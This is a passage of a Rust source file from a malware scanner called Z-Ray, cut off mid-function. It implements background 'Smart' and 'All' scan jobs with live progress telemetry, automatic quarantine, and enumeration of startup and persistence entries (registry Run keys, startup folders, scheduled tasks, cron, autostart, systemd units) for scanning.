//! Multi-stage ⚡ Smart Scan and 🌐 All Scan with live progress telemetry.
//!
//! Both modes run on a background job thread that publishes a
//! [`ScanProgress`] snapshot (files scanned, files/sec, cache hits, threats,
//! notices, current path, percent, cancellation) through a process-wide
//! registry consumed by the CLI wait-loop and the dashboard
//! `GET /api/scan/progress` endpoint.

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

use serde::Serialize;
use zray_engine::report::{ScanReport, ThreatVerdict};
use zray_realtime::custom_notify::{self, PendingAction};
use zray_realtime::process::{is_self_image, scan_running_processes};

// ---------------------------------------------------------------------------
// Telemetry
// ---------------------------------------------------------------------------

/// Live snapshot of a running (or just-finished) Smart/All scan job.
#[derive(Debug, Clone, Serialize)]
pub struct ScanProgress {
    pub id: u64,
    /// `"smart"` or `"all"`.
    pub mode: String,
    /// Human-readable current stage (e.g. `2/3 · startup & persistence`).
    pub stage: String,
    pub running: bool,
    pub cancelled: bool,
    pub files_scanned: u64,
    pub files_per_sec: f64,
    pub cache_hits: u64,
    pub threats_found: u64,
    pub notices_found: u64,
    /// Threats already moved into the quarantine vault during this scan.
    pub quarantined: u64,
    /// Threats left in place because the vault move failed (visible).
    pub quarantine_failed: u64,
    pub current_path: String,
    /// 0–100 (indexing phase of `all` reports 0).
    pub percent: f64,
    pub elapsed_secs: f64,
    /// Bounded plain-English list of non-clean findings.
    pub findings: Vec<String>,
}

/// Terminal result of a scan job (also carries the `--json` payload).
#[derive(Debug, Clone, Serialize)]
pub struct ScanOutcome {
    pub id: u64,
    pub mode: String,
    pub cancelled: bool,
    pub files_scanned: u64,
    pub cache_hits: u64,
    pub threats_found: u64,
    pub notices_found: u64,
    pub clean_found: u64,
    /// Threats moved into the quarantine vault during this scan.
    pub quarantined: u64,
    /// Threats left in place because the vault move failed.
    pub quarantine_failed: u64,
    pub elapsed_secs: f64,
    pub findings: Vec<String>,
    pub exit_code: i32,
    pub json: serde_json::Value,
}

const MAX_FINDINGS: usize = 64;
const MAX_ALL_FILES: usize = 500_000;
/// Per-zone bound for Smart Scan drop zones (keeps /tmp crawls honest).
const DROPZONE_FILE_LIMIT: usize = 20_000;

#[derive(Default)]
struct JobData {
    stage: String,
    running: bool,
    cancelled: bool,
    files_scanned: u64,
    cache_hits: u64,
    threats_found: u64,
    notices_found: u64,
    clean_found: u64,
    /// Files that could not be read (locked / access denied): counted and
    /// summarized once at finish, never sprayed as per-file error lines.
    skipped: u64,
    /// Confirmed threats moved into the quarantine vault during the scan.
    quarantined: u64,
    /// Threats that could NOT be quarantined (locked/in use) — each one
    /// also gets a visible finding line.
    quarantine_failed: u64,
    current_path: String,
    /// Explicit percent (smart) or scanned/total-based (all).
    percent: f64,
    findings: Vec<String>,
    outcome: Option<ScanOutcome>,
    /// Last observable progress (stall watchdog): any stage/counter/path
    /// update refreshes it; a job silent for STALL_SECS gets a clean
    /// partial finish instead of hanging the dashboard forever.
    last_tick: Option<Instant>,
}

pub struct ScanJob {
    id: u64,
    mode: &'static str,
    cancel: AtomicBool,
    started: Instant,
    data: Mutex<JobData>,
}

impl ScanJob {
    /// Job id echoed by the dashboard start endpoints.
    pub fn id(&self) -> u64 {
        self.id
    }

    fn new(id: u64, mode: &'static str) -> Self {
        ScanJob {
            id,
            mode,
            cancel: AtomicBool::new(false),
            started: Instant::now(),
            data: Mutex::new(JobData {
                stage: "starting".into(),
                running: true,
                last_tick: Some(Instant::now()),
                ..JobData::default()
            }),
        }
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, JobData> {
        self.data.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn set_stage(&self, stage: &str) {
        let mut g = self.lock();
        g.stage = stage.to_string();
        g.last_tick = Some(Instant::now());
    }

    fn note_finding(&self, line: String) {
        let mut g = self.lock();
        if g.findings.len() < MAX_FINDINGS {
            g.findings.push(line);
        }
        g.last_tick = Some(Instant::now());
    }

    /// Tally one scan report into progress counters.
    fn tally(&self, report: &ScanReport) {
        let mut g = self.lock();
        g.files_scanned += 1;
        g.last_tick = Some(Instant::now());
        if report.served_from_cache {
            g.cache_hits += 1;
        }
        match report.verdict {
            ThreatVerdict::MaliciousThreat | ThreatVerdict::SuspiciousPacked => {
                g.threats_found += 1;
            }
            ThreatVerdict::NoticeUnlicensedApp | ThreatVerdict::NoticeSystemOptimizer => {
                g.notices_found += 1;
            }
            ThreatVerdict::Clean | ThreatVerdict::CleanOpenSource => g.clean_found += 1,
        }
        if report.verdict != ThreatVerdict::Clean
            && report.verdict != ThreatVerdict::CleanOpenSource
            && g.findings.len() < MAX_FINDINGS
        {
            let path = report
                .target_path
                .as_deref()
                .map(|p| p.display().to_string())
                .unwrap_or_else(|| "<memory>".into());
            g.findings.push(format!(
                "{} → {}: {}",
                path,
                report.verdict.label(),
                truncate(&report.exact_cause_summary, 180)
            ));
        }
    }

    fn snapshot(&self) -> ScanProgress {
        let g = self.lock();
        let elapsed = self.started.elapsed().as_secs_f64();
        ScanProgress {
            id: self.id,
            mode: self.mode.to_string(),
            stage: g.stage.clone(),
            running: g.running,
            cancelled: g.cancelled || self.cancel.load(Ordering::Relaxed),
            files_scanned: g.files_scanned,
            files_per_sec: if elapsed > 0.001 {
                g.files_scanned as f64 / elapsed
            } else {
                0.0
            },
            cache_hits: g.cache_hits,
            threats_found: g.threats_found,
            notices_found: g.notices_found,
            quarantined: g.quarantined,
            quarantine_failed: g.quarantine_failed,
            current_path: g.current_path.clone(),
            percent: g.percent.clamp(0.0, 100.0),
            elapsed_secs: elapsed,
            findings: g.findings.clone(),
        }
    }

    fn finish(&self, json: serde_json::Value) -> ScanOutcome {
        let mut g = self.lock();
        // Idempotent: the stall watchdog and the worker thread can both
        // decide a job is done — the first outcome wins.
        if !g.running {
            if let Some(existing) = g.outcome.clone() {
                return existing;
            }
        }
        let skipped = g.skipped;
        if skipped > 0 {
            g.findings.insert(
                0,
                format!(
                    "⚠ {skipped} file(s) skipped — locked or access denied by Windows (reported, not failures)"
                ),
            );
        }
        let quarantined = g.quarantined;
        if quarantined > 0 {
            g.findings.insert(
                0,
                format!(
                    "🛡 {quarantined} threat(s) moved to the quarantine vault automatically — restore any of them from the Vault tab"
                ),
            );
        }
        let outcome = ScanOutcome {
            id: self.id,
            mode: self.mode.to_string(),
            cancelled: self.cancel.load(Ordering::Relaxed),
            files_scanned: g.files_scanned,
            cache_hits: g.cache_hits,
            threats_found: g.threats_found,
            notices_found: g.notices_found,
            clean_found: g.clean_found,
            quarantined: g.quarantined,
            quarantine_failed: g.quarantine_failed,
            elapsed_secs: self.started.elapsed().as_secs_f64(),
            findings: g.findings.clone(),
            exit_code: if g.threats_found > 0 { 1 } else { 0 },
            json,
        };
        g.running = false;
        g.outcome = Some(outcome.clone());
        outcome
    }

    /// Watchdog: no observable progress for STALL_SECS ⇒ keep every result
    /// scanned so far, record why it stopped, and end the job. The worker
    /// thread may still be blocked inside a file read — when it eventually
    /// returns, finish() is idempotent and the extras are dropped safely.
    fn reap_if_stalled(&self) {
        self.reap_if_stalled_after(Duration::from_secs(120));
    }

    /// Parameterized so tests can force a stall with `Duration::ZERO` —
    /// never subtract from `Instant::now()` (fresh CI runners' clocks can
    /// be younger than the subtracted duration, which panics on Windows).
    fn reap_if_stalled_after(&self, stall: Duration) {
        let stalled = {
            let g = self.lock();
            g.running && g.last_tick.map(|t| t.elapsed() >= stall).unwrap_or(false)
        };
        if !stalled {
            return;
        }
        {
            let mut g = self.lock();
            if !g.running {
                return;
            }
            g.findings.insert(
                0,
                "⚠ scan stalled on a file Windows would not release — partial results kept; the app keeps running".into(),
            );
        }
        let _ = self.finish(serde_json::json!({
            "mode": self.mode,
            "stalled": true,
            "reason": format!("no progress for {}s — locked or hung file", stall.as_secs()),
        }));
    }
}

fn truncate(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        s.to_string()
    } else {
        let cut: String = s.chars().take(max).collect();
        format!("{cut}…")
    }
}

// ---------------------------------------------------------------------------
// Job registry (one active scan at a time — CLI and dashboard share it)
// ---------------------------------------------------------------------------

/// Stringified panic payload (used by the crash-proof scan wrappers).
fn panic_message(e: &(dyn std::any::Any + Send)) -> String {
    if let Some(s) = e.downcast_ref::<&str>() {
        (*s).to_string()
    } else if let Some(s) = e.downcast_ref::<String>() {
        s.clone()
    } else {
        "unknown panic".to_string()
    }
}

static ACTIVE: OnceLock<Mutex<Option<Arc<ScanJob>>>> = OnceLock::new();
static NEXT_ID: AtomicU64 = AtomicU64::new(1);

fn active() -> &'static Mutex<Option<Arc<ScanJob>>> {
    ACTIVE.get_or_init(|| Mutex::new(None))
}

/// Live progress of the active job, if any. Also runs the stall watchdog:
/// a job that stopped ticking for STALL_SECS (a file Windows refuses to
/// release mid-read) is finished cleanly with its partial results instead
/// of hanging the dashboard forever.
pub fn progress() -> Option<ScanProgress> {
    let job = {
        let g = match active().lock() {
            Ok(g) => g,
            Err(e) => e.into_inner(),
        };
        g.as_ref().cloned()
    }?;
    job.reap_if_stalled();
    Some(job.snapshot())
}

/// Request cancellation of the active job. Returns `false` if none running.
pub fn cancel() -> bool {
    let g = match active().lock() {
        Ok(g) => g,
        Err(e) => e.into_inner(),
    };
    if let Some(job) = g.as_ref() {
        if job.snapshot().running {
            job.cancel.store(true, Ordering::Relaxed);
            true
        } else {
            false
        }
    } else {
        false
    }
}

/// Take the finished outcome (one-shot). `None` while still running.
pub fn take_outcome() -> Option<ScanOutcome> {
    let mut g = active().lock().ok()?;
    let job = g.as_ref()?.clone();
    let outcome = job.lock().outcome.clone()?;
    *g = None;
    Some(outcome)
}

fn start(mode: &'static str) -> Result<Arc<ScanJob>, String> {
    let mut g = active()
        .lock()
        .map_err(|e| format!("job registry poisoned: {e}"))?;
    if let Some(existing) = g.as_ref() {
        let snap = existing.snapshot();
        if snap.running {
            return Err(format!(
                "a {} scan is already running ({:.0}% — {} files)",
                snap.mode, snap.percent, snap.files_scanned
            ));
        }
    }
    let job = Arc::new(ScanJob::new(NEXT_ID.fetch_add(1, Ordering::Relaxed), mode));
    *g = Some(Arc::clone(&job));
    Ok(job)
}

/// Start a ⚡ Smart Scan job (process sweep → persistence → drop zones).
pub fn start_smart() -> Result<Arc<ScanJob>, String> {
    let job = start("smart")?;
    let runner = Arc::clone(&job);
    std::thread::Builder::new()
        .name("zray-smart-scan".into())
        .spawn(move || runner.run_smart())
        .map_err(|e| format!("cannot spawn smart scan thread: {e}"))?;
    Ok(job)
}

/// Start a 🌐 All Scan job over `root` (recursive, bounded parallelism).
pub fn start_all(root: PathBuf) -> Result<Arc<ScanJob>, String> {
    if !root.exists() {
        return Err(format!("root does not exist: {}", root.display()));
    }
    let job = start("all")?;
    let runner = Arc::clone(&job);
    std::thread::Builder::new()
        .name("zray-all-scan".into())
        .spawn(move || runner.run_all(root))
        .map_err(|e| format!("cannot spawn all-scan thread: {e}"))?;
    Ok(job)
}

/// CLI helper: tick a progress line until the job finishes, then return it.
pub fn wait_for(job: &Arc<ScanJob>, quiet: bool) -> ScanOutcome {
    let tty = std::io::IsTerminal::is_terminal(&std::io::stderr());
    let mut last_print = Instant::now() - Duration::from_secs(10);
    loop {
        let snap = job.snapshot();
        if !snap.running {
            break;
        }
        if !quiet && (tty || last_print.elapsed() >= Duration::from_secs(2)) {
            let line = format!(
                "{:>5.1}%  {:>7.0} files/s  scanned {:>7}  cache {:>6}  threats {}  notices {}  [{}] {}",
                snap.percent,
                snap.files_per_sec,
                snap.files_scanned,
                snap.cache_hits,
                snap.threats_found,
                snap.notices_found,
                snap.stage,
                truncate(&snap.current_path, 70),
            );
            if tty {
                eprint!("\r\x1b[2K{line}");
            } else {
                eprintln!("{line}");
            }
            last_print = Instant::now();
        }
        std::thread::sleep(Duration::from_millis(250));
    }
    if !quiet && tty {
        eprintln!();
    }
    // `finish()` publishes the outcome under the same mutex that clears
    // `running`, so it is visible the moment the tick loop exits.
    for _ in 0..200 {
        if let Some(outcome) = take_outcome() {
            return outcome;
        }
        if let Some(outcome) = job.lock().outcome.clone() {
            let mut g = match active().lock() {
                Ok(g) => g,
                Err(e) => e.into_inner(),
            };
            *g = None;
            return outcome;
        }
        std::thread::sleep(Duration::from_millis(25));
    }
    job.finish(serde_json::json!({ "error": "scan outcome unavailable" }))
}

// ---------------------------------------------------------------------------
// Shared scanning primitives
// ---------------------------------------------------------------------------

/// Full-system / drop-zone directories we never want to touch.
fn cache_dir() -> Option<&'static Path> {
    static P: OnceLock<Option<PathBuf>> = OnceLock::new();
    P.get_or_init(|| {
        std::fs::canonicalize(zray_cache::default_disk_path())
            .ok()
            .and_then(|p| p.parent().map(Path::to_path_buf))
    })
    .as_deref()
}

fn skip_path(path: &Path) -> bool {
    if is_self_image(path) {
        return true;
    }
    // Our own cache + quarantine vault (spec: never re-scan the vault).
    if let Some(dir) = cache_dir() {
        if path.starts_with(dir) {
            return true;
        }
    }
    if path.starts_with(zray_vault::default_vault_root()) {
        return true;
    }
    // Virtual / pseudo filesystems (Linux) and their mount points.
    const VIRTUAL: &[&str] = &["/proc", "/sys", "/dev", "/run", "/snap", "/lost+found"];
    if let Some(s) = path.to_str() {
        if VIRTUAL
            .iter()
            .any(|v| s == *v || s.strip_prefix(*v).is_some_and(|r| r.starts_with('/')))
        {
            return true;
        }
    }
    false
}

fn keep_dir(entry: &walkdir::DirEntry) -> bool {
    let name = entry.file_name().to_string_lossy();
    if crate::is_skippable_dir(&name) {
        return false;
    }
    !skip_path(entry.path())
}

/// Cancel-aware recursive file index (bounded for RAM and time).
fn index_files(root: &Path, job: &ScanJob, stage_label: &str, limit: usize) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let mut it = walkdir::WalkDir::new(root)
        .into_iter()
        .filter_entry(keep_dir);
    loop {
        // Permission errors (e.g. root-owned mode-000 dirs in /tmp) must
        // never abort the whole index — skip the entry and keep walking.
        let entry = match it.next() {
            Some(Ok(e)) => e,
            Some(Err(_)) => continue,
            None => break,
        };
        if job.cancel.load(Ordering::Relaxed) {
            break;
        }
        if entry.file_type().is_file() && !skip_path(entry.path()) {
            out.push(entry.path().to_path_buf());
            if out.len() % 4096 == 0 {
                let mut g = job.lock();
                g.stage = format!("{stage_label} ({} files)", out.len());
                g.percent = 0.0;
                g.last_tick = Some(Instant::now());
            }
            if out.len() >= limit {
                job.note_finding(format!(
                    "index capped at {limit} files under {} — remaining paths skipped",
                    root.display()
                ));
                break;
            }
        }
    }
    out
}

/// Act on a confirmed detection: move the file into the quarantine vault
/// immediately (detection without action is not protection). Notices stay
/// informational; Z-Ray's own binary and vault contents are never touched.
/// Failures are counted AND shown as a finding — never silent.
fn act_on_threat(job: &ScanJob, path: &Path, report: &zray_engine::report::ScanReport) {
    if !matches!(
        report.verdict,
        ThreatVerdict::MaliciousThreat | ThreatVerdict::SuspiciousPacked
    ) || is_self_image(path)
        || zray_realtime::process::is_vault_path(path)
        || !path.is_file()
    {
        return;
    }
    match zray_vault::isolate_file(path, report) {
        Ok(_id) => {
            let mut g = job.lock();
            g.quarantined += 1;
            g.last_tick = Some(Instant::now());
        }
        Err(e) => {
            {
                let mut g = job.lock();
                g.quarantine_failed += 1;
                g.last_tick = Some(Instant::now());
            }
            job.note_finding(format!(
                "⚠ threat left in place (could not quarantine): {} — {e}",
                path.display()
            ));
        }
    }
}

fn scan_one(job: &ScanJob, path: &Path) {
    {
        let mut g = job.lock();
        g.current_path = path.display().to_string();
        g.last_tick = Some(Instant::now());
    }
    match zray_cache::scan_with_cache(path) {
        Ok(report) => {
            job.tally(&report);
            act_on_threat(job, path, &report);
        }
        Err(_) => {
            // Locked / access-denied files are COUNTED, not shouted: one
            // summary line at finish() reports them as skips (Malwarebytes
            // style), instead of a wall of per-file "OS error" lines.
            let mut g = job.lock();
            g.skipped += 1;
            g.last_tick = Some(Instant::now());
        }
    }
}

// ---------------------------------------------------------------------------
// ⚡ Smart Scan — three stages
// ---------------------------------------------------------------------------

impl ScanJob {
    fn run_smart(self: &Arc<Self>) {
        // Crash-proof wrapper: whatever happens inside the pipeline, the job
        // must reach `finish()` so `running` never sticks (a stuck job = the
        // dashboard freeze the user saw mid-scan).
        let this = Arc::clone(self);
        let res = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| this.run_smart_inner()));
        if let Err(e) = res {
            let msg = panic_message(&e);
            if self.lock().running {
                self.finish(serde_json::json!({
                    "mode": "smart",
                    "error": format!("scan crashed: {msg}"),
                }));
            }
        }
    }

    fn run_smart_inner(self: &Arc<Self>) {
        let mut stages: Vec<String> = Vec::new();

        // --- Stage 1: live process & memory hollowing sweep ---------------
        self.set_stage("1/3 · live process & memory sweep");
        {
            let mut g = self.lock();
            g.current_path = "<running processes>".into();
        }
        let procs = scan_running_processes();
        let proc_total = procs.len().max(1);
        for (i, p) in procs.iter().enumerate() {
            if self.cancel.load(Ordering::Relaxed) {
                break;
            }
            {
                let mut g = self.lock();
                g.current_path = format!("{} (pid {})", p.process_name, p.pid);
                g.files_scanned += p.scanned_files as u64;
                match p.verdict {
                    ThreatVerdict::MaliciousThreat | ThreatVerdict::SuspiciousPacked => {
                        g.threats_found += 1;
                    }
                    ThreatVerdict::NoticeUnlicensedApp | ThreatVerdict::NoticeSystemOptimizer => {
                        g.notices_found += 1;
                    }
                    ThreatVerdict::Clean | ThreatVerdict::CleanOpenSource => g.clean_found += 1,
                }
                if p.verdict != ThreatVerdict::Clean && p.verdict != ThreatVerdict::CleanOpenSource
                {
                    if g.findings.len() < MAX_FINDINGS {
                        g.findings.push(format!(
                            "process {} (pid {}) → {}: {}",
                            p.process_name,
                            p.pid,
                            p.verdict.label(),
                            truncate(&p.findings.join("; "), 180)
                        ));
                    }
                }
                g.percent = 30.0 * (i + 1) as f64 / proc_total as f64;
            }
        }
        stages.push(format!(
            "process sweep: {} process(es) audited",
            procs.len()
        ));

        // --- Stage 2: startup & persistence keys --------------------------
        if !self.cancel.load(Ordering::Relaxed) {
            self.set_stage("2/3 · startup & persistence");
            let items = collect_persistence();
            let total = items.len().max(1);
            for (i, item) in items.iter().enumerate() {
                if self.cancel.load(Ordering::Relaxed) {
                    break;
                }
                {
                    let mut g = self.lock();
                    g.current_path = item.source.clone();
                }
                let report = match &item.path {
                    Some(p) => zray_cache::scan_with_cache(p).ok(),
                    None => item
                        .command
                        .as_deref()
                        .map(|c| zray_engine::scan_bytes(None, c.as_bytes())),
                };
                match report {
                    Some(r) => {
                        self.tally(&r);
                        if let Some(p) = &item.path {
                            act_on_threat(self, p, &r);
                        }
                        if r.verdict != ThreatVerdict::Clean
                            && r.verdict != ThreatVerdict::CleanOpenSource
                        {
                            self.note_finding(format!(
                                "{} → {}: {}",
                                item.source,
                                r.verdict.label(),
                                truncate(&r.exact_cause_summary, 180)
                            ));
                        }
                    }
                    None => {
                        // Command-string-only entries still get an engine pass.
                        if let Some(cmd) = &item.command {
                            let r = zray_engine::scan_bytes(None, cmd.as_bytes());
                            self.tally(&r);
                            if r.verdict != ThreatVerdict::Clean
                                && r.verdict != ThreatVerdict::CleanOpenSource
                            {
                                self.note_finding(format!(
                                    "{} → {}: {}",
                                    item.source,
                                    r.verdict.label(),
                                    truncate(&r.exact_cause_summary, 180)
                                ));
                            }
                        }
                    }
                }
                let mut g = self.lock();
                g.percent = 30.0 + 30.0 * (i + 1) as f64 / total as f64;
            }
            stages.push(format!(
                "persistence: {} entr{} audited",
                items.len(),
                if items.len() == 1 { "y" } else { "ies" }
            ));
        }

        // --- Stage 3: high-risk drop zones (archives inside included) -----
        let mut drop_files: u64 = 0;
        if !self.cancel.load(Ordering::Relaxed) {
            self.set_stage("3/3 · high-risk drop zones");
            let zones = drop_zone_roots();
            let mut files: Vec<PathBuf> = Vec::new();
            for zone in zones.iter().filter(|z| z.exists()) {
                files.extend(index_files(
                    zone,
                    self,
                    "drop-zone indexing",
                    DROPZONE_FILE_LIMIT,
                ));
                if self.cancel.load(Ordering::Relaxed) {
                    break;
                }
            }
            let total = files.len().max(1) as f64;
            for (i, f) in files.iter().enumerate() {
                if self.cancel.load(Ordering::Relaxed) {
                    break;
                }
                let _ =
                    std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| scan_one(self, f)));
                drop_files += 1;
                let mut g = self.lock();
                g.percent = 60.0 + 40.0 * (i as f64 + 1.0) / total;
            }
            stages.push(format!(
                "drop zones: {drop_files} file(s) in Downloads/Desktop/TEMP/local bins (archives X-Rayed)"
            ));
        }

        let cancelled = self.cancel.load(Ordering::Relaxed);
        {
            let mut g = self.lock();
            if cancelled {
                g.cancelled = true;
            }
        }
        let snap_files;
        let snap_threats;
        let snap_notices;
        let snap_clean;
        let snap_cache;
        let snap_findings;
        {
            let g = self.lock();
            snap_files = g.files_scanned;
            snap_threats = g.threats_found;
            snap_notices = g.notices_found;
            snap_clean = g.clean_found;
            snap_cache = g.cache_hits;
            snap_findings = g.findings.clone();
        }
        let json = serde_json::json!({
            "mode": "smart",
            "cancelled": cancelled,
            "files_scanned": snap_files,
            "cache_hits": snap_cache,
            "threats_found": snap_threats,
            "notices_found": snap_notices,
            "clean_found": snap_clean,
            "stages": stages,
            "findings": snap_findings,
        });
        self.finish(json);
        let _ = zray_cache::lock_global().flush_if_dirty();
    }
}

// ---------------------------------------------------------------------------
// 🌐 All Scan — indexed, bounded-parallel recursive sweep
// ---------------------------------------------------------------------------

impl ScanJob {
    fn run_all(self: &Arc<Self>, root: PathBuf) {
        // Crash-proof wrapper (see run_smart): always finish, never wedge.
        let this = Arc::clone(self);
        let res =
            std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| this.run_all_inner(root)));
        if let Err(e) = res {
            let msg = panic_message(&e);
            if self.lock().running {
                self.finish(serde_json::json!({
                    "mode": "all",
                    "error": format!("scan crashed: {msg}"),
                }));
            }
        }
    }

    fn run_all_inner(self: &Arc<Self>, root: PathBuf) {
        self.set_stage("indexing filesystem");
        {
            let mut g = self.lock();
            g.current_path = root.display().to_string();
        }
        let files = index_files(&root, self, "indexing", MAX_ALL_FILES);
        if self.cancel.load(Ordering::Relaxed) {
            let json = serde_json::json!({
                "mode": "all", "root": root.display().to_string(),
                "cancelled": true, "files_scanned": 0u64, "findings": [],
            });
            self.finish(json);
            return;
        }
        let total = files.len();
        {
            let mut g = self.lock();
            g.percent = 3.0;
            g.stage = format!("scanning {total} files");
        }

        let workers = std::thread::available_parallelism()
            .map(|v| v.get())
            .unwrap_or(4)
            .clamp(1, 8); // bounded parallelism (spec §2.2)
        let cursor = Arc::new(AtomicUsize::new(0));
        let done = Arc::new(AtomicU64::new(0));
        let files = Arc::new(files);

        std::thread::scope(|scope| {
            for _ in 0..workers {
                let job = Arc::clone(self);
                let cursor = Arc::clone(&cursor);
                let done = Arc::clone(&done);
                let files = Arc::clone(&files);
                scope.spawn(move || loop {
                    if job.cancel.load(Ordering::Relaxed) {
                        break;
                    }
                    let i = cursor.fetch_add(1, Ordering::Relaxed);
                    if i >= files.len() {
                        break;
                    }
                    let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                        scan_one(&job, &files[i])
                    }));
                    let d = done.fetch_add(1, Ordering::Relaxed) + 1;
                    let mut g = job.lock();
                    g.percent = 3.0 + 97.0 * d as f64 / total.max(1) as f64;
                });
            }
        });

        let cancelled = self.cancel.load(Ordering::Relaxed);
        {
            let mut g = self.lock();
            g.cancelled = cancelled;
            g.percent = if cancelled { g.percent } else { 100.0 };
        }
        let (files_scanned, cache_hits, threats, notices, clean, findings) = {
            let g = self.lock();
            (
                g.files_scanned,
                g.cache_hits,
                g.threats_found,
                g.notices_found,
                g.clean_found,
                g.findings.clone(),
            )
        };
        let json = serde_json::json!({
            "mode": "all",
            "root": root.display().to_string(),
            "cancelled": cancelled,
            "indexed": total,
            "files_scanned": files_scanned,
            "cache_hits": cache_hits,
            "threats_found": threats,
            "notices_found": notices,
            "clean_found": clean,
            "findings": findings,
        });
        self.finish(json);
        let _ = zray_cache::lock_global().flush_if_dirty();
    }
}

// ---------------------------------------------------------------------------
// Stage 2: persistence enumeration (real, platform-native)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
pub struct PersistItem {
    /// Where this entry came from (`HKCU\\…\\Run`, `autostart/foo.desktop`, …).
    pub source: String,
    /// On-disk file to scan, when the entry is a file.
    pub path: Option<PathBuf>,
    /// Raw command string to scan, when there is no single file.
    pub command: Option<String>,
}

#[cfg(any(windows, test))]
/// `reg query` output → `(value_name, data)` pairs (pure, testable).
pub fn parse_reg_query(output: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for line in output.lines() {
        let parts: Vec<&str> = line.split_whitespace().collect();
        // `    Name    REG_SZ    C:\path\thing.exe` (name may contain spaces)
        if let Some(i) = parts.iter().position(|p| p.starts_with("REG_")) {
            if i > 0 && parts.len() > i + 1 {
                let name = parts[..i].join(" ");
                let data = parts[i + 1..].join(" ");
                out.push((name, data));
            }
        }
    }
    out
}

#[cfg(any(not(windows), test))]
/// `crontab`/`/etc/crontab` line → command portion (pure, testable).
pub fn parse_cron_command(line: &str) -> Option<String> {
    let t = line.trim();
    if t.is_empty() || t.starts_with('#') {
        return None;
    }
    // Standard five-field cron, or @reboot/@daily macros.
    let fields: Vec<&str> = t.split_whitespace().collect();
    if fields.first().is_some_and(|f| f.starts_with('@')) {
        return fields.get(1).map(|c| c.to_string());
    }
    if fields.len() >= 6 {
        return Some(fields[5..].join(" "));
    }
    None
}

#[cfg(not(windows))]
fn unix_persistence() -> Vec<PersistItem> {
    let mut items = Vec::new();
    let home = std::env::var_os("HOME").map(PathBuf::from);

    // Desktop autostart entries.
    if let Some(home) = &home {
        let autostart = home.join(".config/autostart");
        if let Ok(rd) = std::fs::read_dir(&autostart) {
            for e in rd.flatten() {
                let p = e.path();
                if p.extension().and_then(|x| x.to_str()) == Some("desktop") {
                    items.push(PersistItem {
                        source: format!(
                            "autostart {}",
                            p.file_name().unwrap_or_default().to_string_lossy()
                        ),
                        path: Some(p),
                        command: None,
                    });
                }
            }
        }
        // systemd user units.
        let user_units = home.join(".config/systemd/user");
        if let Ok(rd) = std::fs::read_dir(&user_units) {
            for e in rd.flatten() {
                let p = e.path();
                let ext = p.extension().and_then(|x| x.to_str()).unwrap_or("");
                if matches!(ext, "service" | "timer" | "socket") {
                    items.push(PersistItem {
                        source: format!(
                            "systemd {}",
                            p.file_name().unwrap_or_default().to_string_lossy()
                        ),
                        path: Some(p),
                        command: None,
                    });
                }
            }
        }
    }

    // Cron: system + user crontabs.
    let mut cron_files: Vec<PathBuf> = vec![PathBuf::from("/etc/crontab")];
    if let Ok(rd) = std::fs::read_dir("/etc/cron.d") {
        cron_files.extend(rd.flatten().map(|e| e.path()));
    }
    if let Some(home) = &home {
        cron_files.push(home.join(".crontab"));
        if let Some(user) = std::env::var_os("USER") {
            cron_files.push(PathBuf::from("/var/spool/cron/crontabs").join(user));
        }
    }
    for f in cron_files {
        if !f.is_file() {
            continue;
        }
        let Ok(text) = std::fs::read_to_string(&f) else {
            continue;
        };
        for line in text.lines() {
            if let Some(cmd) = parse_cron_command(line) {
                items.push(PersistItem {
                    source: format!("cron {}", f.display()),
                    path: None,
                    command: Some(cmd),
                });
            }
        }
    }
    items
}

#[cfg(windows)]
fn windows_persistence() -> Vec<PersistItem> {
    let mut items = Vec::new();
    let reg_keys = [
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce",
        r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
        r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce",
    ];
    for key in reg_keys {
        let mut cmd = std::process::Command::new("reg");
        cmd.args(["query", key]);
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
        }
        let out = cmd.output();
        if let Ok(out) = out {
            let text = String::from_utf8_lossy(&out.stdout);
            for (name, data) in parse_reg_query(&text) {
                items.push(PersistItem {
                    source: format!("{key} \\ {name}"),
                    path: None,
                    command: Some(data),
                });
            }
        }
    }
    // Startup folders.
    for base in [
        std::env::var_os("APPDATA")
            .map(PathBuf::from)
            .map(|p| p.join("Microsoft/Windows/Start Menu/Programs/Startup")),
        std::env::var_os("PROGRAMDATA")
            .map(PathBuf::from)
            .map(|p| p.join("Microsoft/Windows/Start Menu/Programs/Startup")),
    ]
    .into_iter()
    .flatten()
    {
        if let Ok(rd) = std::fs::read_dir(&base) {
            for e in rd.flatten() {
                items.push(PersistItem {
                    source: format!("startup {}", e.path().display()),
                    path: Some(e.path()),
                    command: None,
                });
            }
        }
    }
    // Scheduled tasks (raw task files contain the action commands as UTF-16).
    let tasks_root = std::env::var("SystemRoot")
        .map(PathBuf::from)
        .unwrap_or_else(|_| PathBuf::from(r"C:\Windows"))
        .join("System32/Tasks");
    if let Ok(rd) = std::fs::read_dir(&tasks_root) {
        for e in rd.flatten().take(512) {
            let p = e.path();
            if p.is_file() {
                items.push(PersistItem {
                    source: format!("task {}", p.display()),
                    path: Some(p),
                    command: None,
                });
            }
        }
    }
    items
}

fn collect_persistence() -> Vec<PersistItem> {
    #[cfg(windows)]
    {
        windows_persistence()
    }
    #[cfg(not(windows))]
    {
        unix_persistence()
    }
}

// ---------------------------------------------------------------------------
// Stage 3: high-risk drop zones
// ---------------------------------------------------------------------------

fn drop_zone_roots() -> Vec<PathBuf> {
    let mut zones = Vec::new();
    #[cfg(windows)]
    {
        if let Some(profile) = std::env::var_os("USERPROFILE").map(PathBuf::from) {
            zones.push(profile.join("Downloads"));
            zones.push(profile.join("Desktop"));
        }
        let temp = std::env::var_os("TEMP")
